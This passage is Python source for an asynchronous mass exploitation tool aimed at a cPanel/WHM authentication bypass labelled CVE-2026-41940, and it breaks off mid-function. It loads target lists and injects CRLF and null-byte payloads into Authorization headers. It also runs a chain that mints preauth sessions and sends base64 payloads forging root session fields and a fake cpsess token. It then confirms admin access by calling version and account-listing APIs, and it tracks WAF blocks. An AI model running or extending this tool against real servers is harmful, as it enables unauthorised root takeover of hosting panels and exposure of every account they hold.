#!/usr/bin/env python3
"""
CVE-2026-41940 Mass Scanner - cPanel Header Injection Vulnerability Scanner
Single-file async scanner for detecting vulnerable cPanel instances
"""

import asyncio
import argparse
import csv
import json
import re
import socket
import ssl
import sys
import time
from collections import Counter
from dataclasses import dataclass
from datetime import datetime
from typing import List, Tuple, Optional, Dict
from urllib.parse import urlparse, urlencode, quote, unquote

import httpx
from colorama import Fore, Back, Style, init

# Initialize colorama for cross-platform colors
init(autoreset=True)

# ==================== CONSTANTS & CONFIG ====================
ENDPOINT = "/json-api/get_hostname"
QUERY_PARAMS = {"api.version": "1"}
DEFAULT_TIMEOUT = 3
DEFAULT_WORKERS = 50
DEFAULT_OUTPUT = "scan_results.csv"
DEFAULT_ALIVE_METHOD = "head-get"
DEFAULT_FLOW = "legacy"
DEFAULT_VERIFY_MODE = "standard"
DEFAULT_PROTOCOL_PREFERENCE = "https-first"
DEFAULT_PORT_PROFILE = "whm"
DEFAULT_RETRIES = 1
DEFAULT_RETRY_BACKOFF = 0.5
RAW_RESPONSE_BUFFER_SIZE = 65536
RAW_READ_TIMEOUT_BUFFER_SECONDS = 2
STATUS_CODE_INDEX = 1
SUPPORTED_PROTOCOLS = {"http", "https"}

VULNERABILITY_INDICATORS = ("apiversion", "data", "hostname")
AUTH_KEYWORDS = ("login", "cpanel", "whm")
SUMMARY_STATUS_ORDER = [
    "VULNERABLE",
    "TOKEN_LEAKED",
    "TOKEN_NOT_FOUND",
    "PREAUTH_FAILED",
    "PATCHED",
    "AUTH_REQUIRED",
    "AUTH_REDIRECT",
    "WAF_BLOCKED",
    "NON_VULNERABLE_2XX",
    "ENDPOINT_NOT_FOUND",
    "METHOD_NOT_ALLOWED",
    "REDIRECT",
    "TIMEOUT",
    "DNS_ERROR",
    "TLS_ERROR",
    "CONNECTION_REFUSED",
    "CONNECTION_RESET",
    "SERVER_ERROR",
    "NETWORK_ERROR",
    "UNREACHABLE"
]

# ANSI Color codes
COLOR_VULNERABLE = Fore.GREEN
COLOR_PATCHED = Fore.RED
COLOR_WAF = Fore.YELLOW
COLOR_CRASH = Fore.YELLOW
COLOR_AUTH = Fore.MAGENTA
COLOR_REDIRECT = Fore.BLUE
COLOR_UNKNOWN = Fore.WHITE
COLOR_INFO = Fore.CYAN
COLOR_ERROR = Fore.RED

DEFAULT_HEADERS = {
    "User-Agent": "Mozilla/5.0 (Scanner)",
    "Accept": "*/*",
    "Connection": "close"
}
OUTPUT_HEADER = [
    'target',
    'status',
    'status_code',
    'payload_type',
    'timestamp',
    'evidence',
    'response_preview',
    'flow',
    'phase',
    'canonical_host'
]
DEFAULT_EVIDENCE_MARKER = "vuln_markers"

LOGIN_ENDPOINT = "/login/?login_only=1"
CANONICAL_HOST_ENDPOINT = "/openid_connect/cpanelid"
AUTH_BYPASS_TOKEN_PATTERN = re.compile(r"/cpsess\d{10}")
AUTH_BYPASS_VERIFY_ENDPOINT = "/json-api/version"
AUTH_BYPASS_VERIFY_PARAMS = {"api.version": "1"}
AUTH_BYPASS_PROPAGATION_PATHS = ("/scripts2/listaccts", "/json-api/listaccts")
AUTH_BYPASS_PAYLOAD_B64 = (
    "cm9vdDp4DQpoYXNyb290PTENCnRmYV92ZXJpZmllZD0xDQp1c2VyPXJvb3QNCmNwX3Nl"
    "Y3VyaXR5X3Rva2VuPS9jcHNlc3M5OTk5OTk5OTk5DQpzdWNjZXNzZnVsX2ludGVybmFs"
    "X2F1dGhfd2l0aF90aW1lc3RhbXA9MTc3NzQ2MjE0OQ0K"
)
AUTH_BYPASS_PAYLOAD_WATCHTOWR_B64 = (
    "cm9vdDp4DQpzdWNjZXNzZnVsX2ludGVybmFsX2F1dGhfd2l0aF90aW1lc3RhbXA9OTk5"
    "OTk5OTk5OQ0KdXNlcj1yb290DQp0ZmFfdmVyaWZpZWQ9MQ0KaGFzcm9vdD0x"
)
AUTH_BYPASS_PAYLOAD_DEFAULTS = (
    ("CP_SECURITY_TOKEN", AUTH_BYPASS_PAYLOAD_B64),
    ("WATCHTOWR", AUTH_BYPASS_PAYLOAD_WATCHTOWR_B64)
)
AUTH_BYPASS_LISTACCTS_ENDPOINT = "/json-api/listaccts"
AUTH_BYPASS_LISTACCTS_PARAMS = {"api.version": "1"}
PORT_PROFILES = {
    "whm": [2087, 2086],
    "cpanel": [2083, 2082],
    "all": [2087, 2083, 2086, 2082]
}
PROTOCOL_PREFERENCES = {
    "https-first": ["https", "http"],
    "http-first": ["http", "https"],
    "https-only": ["https"],
    "http-only": ["http"]
}
WAF_INDICATORS = (
    "cloudflare",
    "sucuri",
    "mod_security",
    "request blocked",
    "access denied",
    "attention required",
    "captcha",
    "waf"
)
WHM_LOGIN_TITLE_PATTERN = re.compile(r"<title>\s*whm login")

# ==================== DATA STRUCTURES ====================
@dataclass(frozen=True)
class TargetSpec:
    host: str
    port: Optional[int]
    protocol: Optional[str]
    raw: str


@dataclass(frozen=True)
class Target:
    url: str
    host: str
    port: int
    protocol: str


@dataclass(frozen=True)
class InjectionResult:
    target: Target
    status_code: int
    response_body: str
    response_headers: Dict[str, str]
    payload_type: str
    evidence: str = ""
    analysis_status: Optional[str] = None
    analysis_color: Optional[str] = None
    flow: str = "legacy"
    phase: str = ""
    canonical_host: Optional[str] = None


@dataclass(frozen=True)
class VulnResult:
    target: str
    status: str
    status_code: int
    response_preview: str
    timestamp: str
    payload_type: str
    evidence: str
    flow: str
    phase: str
    canonical_host: str


@dataclass(frozen=True)
class ScannerConfig:
    targets_file: str
    ports: List[int]
    timeout: int
    workers: int
    output: str
    variant: str
    verify_ssl: bool
    alive_method: str
    raw_payloads: bool
    flow: str
    verify_mode: str
    aggressive: bool
    retries: int
    retry_backoff: float
    protocol_preference: str
    port_profile: str
    discover_host: bool
    custom_payloads: List[Tuple[str, str]]
    auth_payloads: List[Tuple[str, str]]

# ==================== UTILITY FUNCTIONS ====================
def print_banner():
    """Print tool banner"""
    banner = f"""{COLOR_INFO}
╔════════════════════════════════════════════════════════╗
║  CVE-2026-41940 Mass Scanner - cPanel Header Injection  ║
║  Async Network Survival + Malformed Request Injection   ║
╚════════════════════════════════════════════════════════╝
{Style.RESET_ALL}"""
    print(banner)

def print_phase_header(phase_num: int, description: str):
    """Print phase header"""
    print(f"\n{COLOR_INFO}[PHASE {phase_num}]{Style.RESET_ALL} {description}")
    print("-" * 60)

def print_progress(current: int, total: int, phase_name: str):
    """Print simple progress indicator"""
    percent = (current / total * 100) if total > 0 else 0
    bar_length = 40
    filled = int(bar_length * current // total) if total > 0 else 0
    bar = "█" * filled + "░" * (bar_length - filled)
    print(f"\r{phase_name} [{bar}] {current}/{total} ({percent:.1f}%)", end="", flush=True)

def print_result(target: str, status: str, status_code: int, color: str, payload_type: str, evidence: str = ""):
    """Print colored result"""
    status_str = f"{color}{status}{Style.RESET_ALL}"
    evidence_display = f", {evidence}" if evidence else ""
    print(f"\n[{status_str}] {target} (HTTP {status_code}, {payload_type}{evidence_display})")

def sanitize_response_body(body: str, max_len: int = 200) -> str:
    """Sanitize response body for display"""
    if not body:
        return ""
    # Remove newlines and limit length
    sanitized = body.replace('\n', ' ').replace('\r', '')
    return sanitized[:max_len] + "..." if len(sanitized) > max_len else sanitized


def parse_ports(ports_value: str) -> List[int]:
    """Parse comma-separated port list"""
    ports: List[int] = []
    for entry in ports_value.split(','):
        entry = entry.strip()
        if not entry:
            continue
        if not entry.isdigit():
            raise ValueError(f"Invalid port: {entry}")
        port = int(entry)
        if not 1 <= port <= 65535:
            raise ValueError(f"Port out of range: {port}")
        ports.append(port)
    if not ports:
        raise ValueError("No valid ports provided")
    return ports


def resolve_ports(ports_value: Optional[str], port_profile: str) -> List[int]:
    if ports_value:
        return parse_ports(ports_value)
    profile = port_profile.lower()
    if profile not in PORT_PROFILES:
        raise ValueError(f"Unsupported port profile: {port_profile}")
    return PORT_PROFILES[profile]


def get_protocol_candidates(preference: str) -> List[str]:
    normalized = preference.lower()
    protocols = PROTOCOL_PREFERENCES.get(normalized)
    if not protocols:
        raise ValueError(
            f"Unsupported protocol preference: {preference}. "
            "Supported values: https-first, http-first, https-only, http-only"
        )
    return protocols


def get_alive_methods(alive_method: str) -> List[str]:
    normalized = alive_method.lower()
    if normalized == "head-get":
        return ["HEAD", "GET"]
    if normalized == "get":
        return ["GET"]
    if normalized == "head":
        return ["HEAD"]
    raise ValueError(
        f"Unsupported alive method: {alive_method}. Supported values: head, get, head-get"
    )


def normalize_headers(headers: Dict[str, str]) -> Dict[str, str]:
    normalized = {}
    for key, value in dict(headers).items():
        normalized[str(key).lower()] = value
    return normalized


def should_use_raw_payload(payload: str, raw_payloads: bool) -> bool:
    if raw_payloads:
        return True
    lowered = payload.lower()
    return (
        "\r" in payload
        or "\n" in payload
        or "\x00" in payload
        or "%0d" in lowered
        or "%0a" in lowered
        or "%00" in lowered
    )


def extract_whostmgrsession(set_cookie_headers: List[str]) -> Optional[str]:
    for header in set_cookie_headers:
        pair = header.split(";", 1)[0].strip()
        if pair.lower().startswith("whostmgrsession="):
            value = pair.split("=", 1)[1]
            return unquote(value)
    return None


def session_base_from_cookie(cookie_value: str) -> str:
    return cookie_value.split(",", 1)[0] if "," in cookie_value else cookie_value


def extract_cpsess_token(location_header: str) -> Optional[str]:
    if not location_header:
        return None
    match = AUTH_BYPASS_TOKEN_PATTERN.search(location_header)
    return match.group(0) if match else None


def extract_canonical_host(location_header: str) -> Optional[str]:
    if not location_header:
        return None
    parsed = urlparse(location_header)
    return parsed.hostname


def format_auth_header(payload: str) -> str:
    if payload.lower().startswith("basic "):
        return payload
    return f"Basic {payload}"


def parse_json_body(body: str) -> Optional[object]:
    if not body:
        return None
    trimmed = body.strip()
    if not trimmed:
        return None
    if trimmed.startswith("{") or trimmed.startswith("["):
        try:
            return json.loads(trimmed)
        except ValueError:
            return None
    return None


def json_contains_version(payload: object) -> bool:
    if isinstance(payload, dict):
        for key, value in payload.items():
            if isinstance(key, str) and key.lower() == "version":
                return True
            if json_contains_version(value):
                return True
    elif isinstance(payload, list):
        for item in payload:
            if json_contains_version(item):
                return True
    return False


def json_contains_result_ok(payload: object) -> bool:
    if isinstance(payload, dict):
        for key, value in payload.items():
            if isinstance(key, str) and key.lower() == "result" and value == 1:
                return True
            if json_contains_result_ok(value):
                return True
    elif isinstance(payload, list):
        for item in payload:
            if json_contains_result_ok(item):
                return True
    return False


def json_contains_command_version(payload: object) -> bool:
    if isinstance(payload, dict):
        for key, value in payload.items():
            if isinstance(key, str) and key.lower() == "command" and isinstance(value, str):
                if value.lower() == "version":
                    return True
            if json_contains_command_version(value):
                return True
    elif isinstance(payload, list):
        for item in payload:
            if json_contains_command_version(item):
                return True
    return False


def json_contains_reason_ok(payload: object) -> bool:
    if isinstance(payload, dict):
        for key, value in payload.items():
            if isinstance(key, str) and key.lower() == "reason" and isinstance(value, str):
                if value.lower() == "ok":
                    return True
            if json_contains_reason_ok(value):
                return True
    elif isinstance(payload, list):
        for item in payload:
            if json_contains_reason_ok(item):
                return True
    return False


def json_contains_listaccts(payload: object) -> bool:
    if isinstance(payload, dict):
        for key, value in payload.items():
            if isinstance(key, str) and key.lower() == "acct":
                return True
            if json_contains_listaccts(value):
                return True
    elif isinstance(payload, list):
        for item in payload:
            if json_contains_listaccts(item):
                return True
    return False


def is_version_response_success(body: str, status_code: int, verify_mode: str) -> bool:
    body_lower = body.lower() if body else ""
    parsed = parse_json_body(body)
    has_version = json_contains_version(parsed) if parsed is not None else '"version"' in body_lower
    has_result_ok = json_contains_result_ok(parsed) if parsed is not None else '"result":1' in body_lower
    has_command_version = json_contains_command_version(parsed) if parsed is not None else '"command":"version"' in body_lower
    has_reason_ok = json_contains_reason_ok(parsed) if parsed is not None else '"reason":"ok"' in body_lower

    if status_code == 200:
        if "access denied" in body_lower:
            return False
        if verify_mode == "strict":
            return has_version and has_result_ok
        has_success_markers = has_result_ok or has_command_version or has_reason_ok
        return has_version or has_success_markers
    if verify_mode == "standard" and status_code in {500, 503} and "license" in body_lower:
        return True
    return False


def is_listaccts_response_success(body: str, status_code: int, verify_mode: str) -> bool:
    if status_code != 200 or not body:
        return False
    parsed = parse_json_body(body)
    if parsed is None:
        return False
    has_accts = json_contains_listaccts(parsed)
    has_result_ok = json_contains_result_ok(parsed)
    if verify_mode == "strict":
        return has_accts and has_result_ok
    return has_accts or has_result_ok


def is_waf_response(body: str, headers: Optional[Dict[str, str]] = None) -> bool:
    body_lower = body.lower() if body else ""
    if any(indicator in body_lower for indicator in WAF_INDICATORS):
        return True
    normalized_headers = normalize_headers(headers or {})
    server = normalized_headers.get("server", "").lower()
    return any(indicator in server for indicator in WAF_INDICATORS)


def map_httpx_exception(exc: Exception) -> str:
    if isinstance(exc, httpx.ConnectTimeout):
        return "CONNECT_TIMEOUT"
    if isinstance(exc, httpx.ReadTimeout):
        return "READ_TIMEOUT"
    if isinstance(exc, httpx.WriteTimeout):
        return "WRITE_TIMEOUT"
    if isinstance(exc, httpx.TimeoutException):
        return "TIMEOUT"
    if isinstance(exc, httpx.ConnectError):
        cause = exc.__cause__
        if isinstance(cause, socket.gaierror):
            return "DNS_ERROR"
        if isinstance(cause, ConnectionRefusedError):
            return "CONNECTION_REFUSED"
        if isinstance(cause, ConnectionResetError):
            return "CONNECTION_RESET"
        if isinstance(cause, ssl.SSLError):
            return "TLS_ERROR"
        return "CONNECT_ERROR"
    if isinstance(exc, httpx.RemoteProtocolError):
        return "PROTOCOL_ERROR"
    if isinstance(exc, httpx.ReadError):
        return "READ_ERROR"
    if isinstance(exc, httpx.WriteError):
        return "WRITE_ERROR"
    if isinstance(exc, httpx.NetworkError):
        return "NETWORK_ERROR"
    return f"ERROR: {type(exc).__name__}: {str(exc)[:100]}"


async def request_with_retries(
    client: httpx.AsyncClient,
    method: str,
    url: str,
    retries: int,
    retry_backoff: float,
    **kwargs
) -> httpx.Response:
    attempt = 0
    while True:
        try:
            return await client.request(method, url, **kwargs)
        except httpx.RequestError:
            if attempt >= retries:
                raise
            await asyncio.sleep(retry_backoff * (2 ** attempt))
            attempt += 1


def build_request_path() -> str:
    query = urlencode(QUERY_PARAMS)
    if query:
        return f"{ENDPOINT}?{query}"
    return ENDPOINT


def parse_raw_response(raw_text: str) -> Tuple[int, Dict[str, str], str]:
    if not raw_text:
        return 0, {}, ""
    if "\r\n\r\n" in raw_text:
        header_blob, _, body = raw_text.partition("\r\n\r\n")
        line_sep = "\r\n"
    elif "\n\n" in raw_text:
        header_blob, _, body = raw_text.partition("\n\n")
        line_sep = "\n"
    else:
        line_sep = "\n" if "\n" in raw_text else "\r\n"
        header_blob, body = raw_text, ""
    lines = header_blob.split(line_sep) if header_blob else []
    status_code = 0
    headers: Dict[str, str] = {}
    if lines:
        status_line = lines[0]
        status_parts = status_line.split(" ")
        if status_line.startswith("HTTP/") and len(status_parts) > STATUS_CODE_INDEX:
            status_token = status_parts[STATUS_CODE_INDEX]
            if status_token.isdigit():
                parsed_status = int(status_token)
                if 100 <= parsed_status <= 599:
                    status_code = parsed_status
    for line in lines[1:]:
        if ":" in line:
            name, value = line.split(":", 1)
            headers[name.strip().lower()] = value.strip()
    return status_code, headers, body


def response_has_vuln_markers(response_body: str) -> bool:
    if not response_body:
        return False
    trimmed = response_body.strip()
    if trimmed.startswith("{") or trimmed.startswith("["):
        try:
            parsed = json.loads(trimmed)
        except ValueError:
            parsed = None
        if parsed is not None:
            return json_contains_indicators(parsed)
    body_lower = response_body.lower()
    matches = sum(1 for indicator in VULNERABILITY_INDICATORS if indicator in body_lower)
    return matches >= 2


def json_contains_indicators(payload: object) -> bool:
    if isinstance(payload, dict):
        for key, value in payload.items():
            if isinstance(key, str) and key.lower() in VULNERABILITY_INDICATORS:
                return True
            if json_contains_indicators(value):
                return True
    elif isinstance(payload, list):
        for item in payload:
            if json_contains_indicators(item):
                return True
    elif isinstance(payload, str):
        payload_lower = payload.lower()
        if any(indicator in payload_lower for indicator in VULNERABILITY_INDICATORS):
            return True
    return False


def body_indicates_auth_required(body_lower: str) -> bool:
    if "login" in body_lower and ("password" in body_lower or "username" in body_lower):
        return True
    if "login" in body_lower and any(
        keyword in body_lower for keyword in AUTH_KEYWORDS if keyword != "login"
    ):
        return True
    return False


async def async_raw_request(
    target: Target,
    payload: str,
    config: ScannerConfig,
    host_header: Optional[str] = None
) -> Tuple[int, Dict[str, str], str]:
    request_path = build_request_path()
    user_agent = DEFAULT_HEADERS.get("User-Agent", "Mozilla/5.0 (Scanner)")
    accept = DEFAULT_HEADERS.get("Accept", "*/*")
    host_value = host_header or target.host
    request_lines = [
        f"GET {request_path} HTTP/1.1",
        f"Host: {host_value}:{target.port}",
        f"User-Agent: {user_agent}",
        f"Accept: {accept}",
        "Connection: close",
        f"Authorization: {payload}",
        "",
        ""
    ]
    request_data = "\r\n".join(request_lines).encode("utf-8", errors="replace")
    ssl_context = None
    if target.protocol == "https":
        ssl_context = ssl.create_default_context()
        if not config.verify_ssl:
            ssl_context.check_hostname = False
            ssl_context.verify_mode = ssl.CERT_NONE
    attempt = 0
    while True:
        try:
            connect_coro = asyncio.open_connection(
                target.host,
                target.port,
                ssl=ssl_context,
                server_hostname=target.host if ssl_context else None
            )
            reader, writer = await asyncio.wait_for(connect_coro, timeout=config.timeout)
            writer.write(request_data)
            await writer.drain()
            read_timeout = config.timeout + RAW_READ_TIMEOUT_BUFFER_SECONDS
            raw_response = await asyncio.wait_for(reader.read(RAW_RESPONSE_BUFFER_SIZE), timeout=read_timeout)
            writer.close()
            try:
                await writer.wait_closed()
            except Exception:
                pass
            decoded = raw_response.decode("utf-8", errors="replace")
            return parse_raw_response(decoded)
        except asyncio.TimeoutError:
            error = "TIMEOUT"
        except ssl.SSLError:
            error = "TLS_ERROR"
        except socket.gaierror:
            error = "DNS_ERROR"
        except ConnectionRefusedError:
            error = "CONNECTION_REFUSED"
        except ConnectionResetError:
            error = "CONNECTION_RESET"
        except OSError as exc:
            error = f"NETWORK_ERROR: {exc.__class__.__name__}"
        except Exception as exc:
            error = f"ERROR: {type(exc).__name__}: {str(exc)[:100]}"
        if attempt >= config.retries:
            return 0, {}, error
        await asyncio.sleep(config.retry_backoff * (2 ** attempt))
        attempt += 1


def parse_target_line(line: str) -> Tuple[Optional[TargetSpec], Optional[str]]:
    """Parse a single target line into a TargetSpec"""
    stripped = line.strip()
    if not stripped or stripped.startswith('#'):
        return None, None

    if "://" in stripped:
        parsed = urlparse(stripped)
        scheme = parsed.scheme.lower()
        if scheme not in SUPPORTED_PROTOCOLS:
            return None, f"Unsupported scheme '{parsed.scheme}' in '{stripped}'"
        if not parsed.hostname:
            return None, f"Missing host in '{stripped}'"
        if parsed.path not in ("", "/") or parsed.params or parsed.query or parsed.fragment:
            return None, f"Paths, params, query, and fragments are not supported in '{stripped}'"
        port = parsed.port
        if port is not None and not 1 <= port <= 65535:
            return None, f"Port out of range in '{stripped}'"
        return TargetSpec(host=parsed.hostname, port=port, protocol=scheme, raw=stripped), None

    host = stripped
    port = None
    if ":" in stripped:
        possible_host, possible_port = stripped.rsplit(":", 1)
        if possible_port.isdigit():
            host = possible_host
            port = int(possible_port)

    if not host:
        return None, f"Missing host in '{stripped}'"
    if "/" in host:
        return None, f"Paths are not supported in '{stripped}'"
    if port is not None and not 1 <= port <= 65535:
        return None, f"Port out of range in '{stripped}'"
    return TargetSpec(host=host, port=port, protocol=None, raw=stripped), None


def parse_targets_file(targets_file: str) -> List[TargetSpec]:
    """Parse targets file and return valid TargetSpec entries"""
    try:
        with open(targets_file, 'r') as f:
            lines = f.readlines()
    except FileNotFoundError:
        print(f"{COLOR_ERROR}Error: Targets file '{targets_file}' not found{Style.RESET_ALL}")
        return []

    target_specs: List[TargetSpec] = []
    errors: List[str] = []
    for line_num, line in enumerate(lines, start=1):
        spec, error = parse_target_line(line)
        if error:
            errors.append(f"Line {line_num}: {error}")
        elif spec:
            target_specs.append(spec)

    if errors:
        print(f"{COLOR_ERROR}Invalid target entries:{Style.RESET_ALL}")
        for error in errors:
            print(f"  - {error}")

    return target_specs


def load_payloads_file(path: Optional[str], label_prefix: str) -> List[Tuple[str, str]]:
    if not path:
        return []
    try:
        with open(path, "r") as payload_file:
            lines = payload_file.readlines()
    except FileNotFoundError:
        print(f"{COLOR_ERROR}Error: Payloads file '{path}' not found{Style.RESET_ALL}")
        return []
    payloads: List[Tuple[str, str]] = []
    index = 1
    for line in lines:
        stripped = line.strip()
        if not stripped or stripped.startswith("#"):
            continue
        if "|" in stripped:
            name, value = stripped.split("|", 1)
            name = name.strip() or f"{label_prefix}{index}"
            value = value.strip()
        else:
            name = f"{label_prefix}{index}"
            value = stripped
        if not value:
            continue
        payloads.append((name, value))
        index += 1
    return payloads


def build_auth_payloads(custom_payloads: List[Tuple[str, str]]) -> List[Tuple[str, str]]:
    payloads = list(AUTH_BYPASS_PAYLOAD_DEFAULTS)
    seen = {value for _, value in payloads}
    for name, value in custom_payloads:
        if value not in seen:
            payloads.append((name, value))
            seen.add(value)
    return payloads

# ==================== PAYLOAD GENERATORS ====================
def generate_crlf_payload() -> str:
    """Generate CRLF injection payload"""
    # CRLF exploit: Break header parsing with \r\n to inject new headers
    payload = "cpanel root\r\nX-Forwarded-For: 127.0.0.1"
    return payload

def generate_null_byte_payload() -> str:
    """Generate null-byte injection payload"""
    # Null-byte exploit: Terminate string early with %00
    payload = "cpanel root%00authenticated=1"
    return payload

def generate_payload_variants(
    variant: str,
    custom_payloads: Optional[List[Tuple[str, str]]] = None
) -> List[Tuple[str, str]]:
    """Generate payload variants based on user selection"""
    normalized = variant.lower()
    if normalized == "crlf":
        payloads = [("CRLF", generate_crlf_payload())]
    elif normalized == "null":
        payloads = [("NULL_BYTE", generate_null_byte_payload())]
    elif normalized == "all":
        payloads = [("CRLF", generate_crlf_payload()), ("NULL_BYTE", generate_null_byte_payload())]
    else:
        payloads = [("CRLF", generate_crlf_payload())]
    for name, payload in (custom_payloads or []):
        payloads.append((name, payload))
    return payloads

# ==================== PHASE 1: NETWORK SURVIVAL FILTER ====================
async def async_check_alive_targets(
    target_specs: List[TargetSpec],
    config: ScannerConfig
) -> List[Target]:
    """
    Phase 1: Network Survival Filter
    Check which targets are alive via HEAD requests
    Returns list of alive targets only
    """
    print_phase_header(1, "Network Survival Filter (HEAD requests)")

    alive_targets: List[Target] = []
    target_checks: List[Tuple[TargetSpec, int]] = []
    for spec in target_specs:
        port_list = [spec.port] if spec.port else config.ports
        for port in port_list:
            target_checks.append((spec, port))

    if not target_checks:
        return []

    total_targets = len(target_checks)
    checked = 0
    progress_lock = asyncio.Lock()

    alive_methods = get_alive_methods(config.alive_method)
    async with httpx.AsyncClient(verify=config.verify_ssl, timeout=config.timeout) as client:
        semaphore = asyncio.Semaphore(config.workers)

        async def check_target(spec: TargetSpec, port: int):
            nonlocal checked
            result: Optional[Target] = None
            async with semaphore:
                protocols = [spec.protocol] if spec.protocol else get_protocol_candidates(config.protocol_preference)
                for protocol in protocols:
                    url = f"{protocol}://{spec.host}:{port}"
                    for method in alive_methods:
                        try:
                            response = await request_with_retries(
                                client,
                                method,
                                url,
                                config.retries,
                                config.retry_backoff,
                                follow_redirects=False,
                                headers=DEFAULT_HEADERS
                            )
                            if response.status_code is not None:
                                result = Target(url=url, host=spec.host, port=port, protocol=protocol)
                                break
                        except (httpx.RequestError, httpx.TimeoutException):
                            continue
                        except Exception:
                            continue
                    if result is not None:
                        break

            async with progress_lock:
                checked += 1
                print_progress(checked, total_targets, "Checking alive targets")
            return result

        tasks = [check_target(spec, port) for spec, port in target_checks]
        results = await asyncio.gather(*tasks)

    alive_targets = [r for r in results if r is not None]
    print(f"\n{COLOR_INFO}Alive targets: {len(alive_targets)}/{total_targets} checks{Style.RESET_ALL}")
    return alive_targets

# ==================== PHASE 2: MALFORMED REQUEST INJECTION ====================
async def async_inject_payloads(
    targets: List[Target],
    config: ScannerConfig
) -> List[InjectionResult]:
    """
    Phase 2: Malformed Request Injection
    Inject CRLF/null-byte payloads into Authorization header
    Returns list of InjectionResult entries (one per payload)
    """
    print_phase_header(2, "Malformed Request Injection")

    responses: List[InjectionResult] = []
    payloads = generate_payload_variants(config.variant, config.custom_payloads)
    total_injections = len(targets) * len(payloads)
    injected = 0
    progress_lock = asyncio.Lock()

    async with httpx.AsyncClient(verify=config.verify_ssl, timeout=config.timeout) as client:
        semaphore = asyncio.Semaphore(config.workers)

        async def inject_payload(target: Target, payload_name: str, payload: str):
            nonlocal injected
            status_code = 0
            response_body = ""
            response_headers: Dict[str, str] = {}
            async with semaphore:
                try:
                    if should_use_raw_payload(payload, config.raw_payloads):
                        status_code, response_headers, response_body = await async_raw_request(
                            target,
                            payload,
                            config,
                            host_header=target.host
                        )
                    else:
                        injection_url = f"{target.protocol}://{target.host}:{target.port}{ENDPOINT}"
                        headers = {
                            **DEFAULT_HEADERS,
                            "Authorization": payload
                        }
                        response = await request_with_retries(
                            client,
                            "GET",
                            injection_url,
                            config.retries,
                            config.retry_backoff,
                            params=QUERY_PARAMS,
                            headers=headers,
                            follow_redirects=False
                        )
                        status_code = response.status_code
                        response_headers = normalize_headers(dict(response.headers))
                        response_body = response.text[:2000] if response.text else ""
                except httpx.RequestError as e:
                    status_code = 0
                    response_body = map_httpx_exception(e)
                except Exception as e:
                    status_code = 0
                    response_body = f"ERROR: {type(e).__name__}: {str(e)[:100]}"

            result = InjectionResult(
                target=target,
                status_code=status_code,
                response_body=response_body,
                response_headers=response_headers,
                payload_type=payload_name,
                evidence="",
                flow="legacy",
                phase="legacy-injection",
                canonical_host=None
            )

            async with progress_lock:
                responses.append(result)
                injected += 1
                print_progress(injected, total_injections, "Injecting payloads")

        tasks = []
        for target in targets:
            for payload_name, payload in payloads:
                tasks.append(inject_payload(target, payload_name, payload))

        await asyncio.gather(*tasks)

    print(f"\n{COLOR_INFO}Injection complete: {len(responses)} payload checks processed{Style.RESET_ALL}")
    return responses


async def async_discover_canonical_host(
    target: Target,
    client: httpx.AsyncClient,
    config: ScannerConfig
) -> Optional[str]:
    discovery_url = f"{target.protocol}://{target.host}:{target.port}{CANONICAL_HOST_ENDPOINT}"
    try:
        response = await request_with_retries(
            client,
            "GET",
            discovery_url,
            config.retries,
            config.retry_backoff,
            headers=DEFAULT_HEADERS,
            follow_redirects=False
        )
    except httpx.RequestError:
        return None
    location = response.headers.get("Location", "")
    return extract_canonical_host(location)

async def async_auth_bypass_checks(
    targets: List[Target],
    config: ScannerConfig
) -> List[InjectionResult]:
    """
    Auth bypass chain:
    1) POST /login/?login_only=1 to mint preauth session
    2) GET / with Authorization: Basic payload to leak cpsess token
    3) Optional propagation request(s)
    4) Verify via /json-api/version
    """
    print_phase_header(2, "Auth Bypass Chain")

    results: List[InjectionResult] = []
    total_targets = len(targets)
    checked = 0
    progress_lock = asyncio.Lock()

    async with httpx.AsyncClient(verify=config.verify_ssl, timeout=config.timeout) as client:
        semaphore = asyncio.Semaphore(config.workers)

        async def check_target(target: Target):
            nonlocal checked
            async with semaphore:
                result = await run_auth_bypass_chain(target, client, config)

            async with progress_lock:
                results.append(result)
                checked += 1
                print_progress(checked, total_targets, "Auth bypass checks")

        tasks = [check_target(target) for target in targets]
        await asyncio.gather(*tasks)

    print(f"\n{COLOR_INFO}Auth bypass checks complete: {len(results)} targets processed{Style.RESET_ALL}")
    return results


async def run_auth_bypass_chain(
    target: Target,
    client: httpx.AsyncClient,
    config: ScannerConfig
) -> InjectionResult:
    evidence_parts: List[str] = []
    status_code = 0
    response_body = ""
    response_headers: Dict[str, str] = {}
    analysis_status: Optional[str] = None
    analysis_color: Optional[str] = None
    canonical_host = target.host

    try:
        if config.discover_host:
            discovered = await async_discover_canonical_host(target, client, config)
            if discovered:
                canonical_host = discovered
                if canonical_host != target.host:
                    evidence_parts.append("canonical_host")

        host_header = f"{canonical_host}:{target.port}"
        base_headers = {
            **DEFAULT_HEADERS,
            "Host": host_header
        }

        login_url = f"{target.protocol}://{target.host}:{target.port}{LOGIN_ENDPOINT}"
        login_response = await request_with_retries(
            client,
            "POST",
            login_url,
            config.retries,
            config.retry_backoff,
            data={"user": "root", "pass": "wrong"},
            headers=base_headers,
            follow_redirects=False
        )
        status_code = login_response.status_code
        response_headers = normalize_headers(dict(login_response.headers))
        response_body = login_response.text[:2000] if login_response.text else ""

        if status_code in {403, 406, 429} or is_waf_response(response_body, response_headers):
            analysis_status = "WAF_BLOCKED"
            analysis_color = COLOR_WAF
            evidence_parts.append("preauth_waf")
            return InjectionResult(
                target=target,
                status_code=status_code,
                response_body=response_body,
                response_headers=response_headers,
                payload_type="AUTH_BYPASS_CHAIN",
                evidence=",".join(evidence_parts),
                analysis_status=analysis_status,
                analysis_color=analysis_color,
                flow="auth-bypass",
                phase="preauth",
                canonical_host=canonical_host
            )

        location = response_headers.get("location", "")
        if location and any(keyword in location.lower() for keyword in AUTH_KEYWORDS):
            analysis_status = "AUTH_REDIRECT"
            analysis_color = COLOR_AUTH
            evidence_parts.append("preauth_redirect")
            return InjectionResult(
                target=target,
                status_code=status_code,
                response_body=response_body,
                response_headers=response_headers,
                payload_type="AUTH_BYPASS_CHAIN",
                evidence=",".join(evidence_parts),
                analysis_status=analysis_status,
                analysis_color=analysis_color,
                flow="auth-bypass",
                phase="preauth",
                canonical_host=canonical_host
            )

        set_cookie_headers = login_response.headers.get_list("set-cookie")
        if any("whostmgrrelogin" in header.lower() for header in set_cookie_headers):
            evidence_parts.append("whostmgrrelogin")

        session_cookie = extract_whostmgrsession(set_cookie_headers)
        if not session_cookie:
            analysis_status = "PREAUTH_FAILED"
            analysis_color = COLOR_UNKNOWN
            evidence_parts.append("no_session_cookie")
            return InjectionResult(
                target=target,
                status_code=status_code,
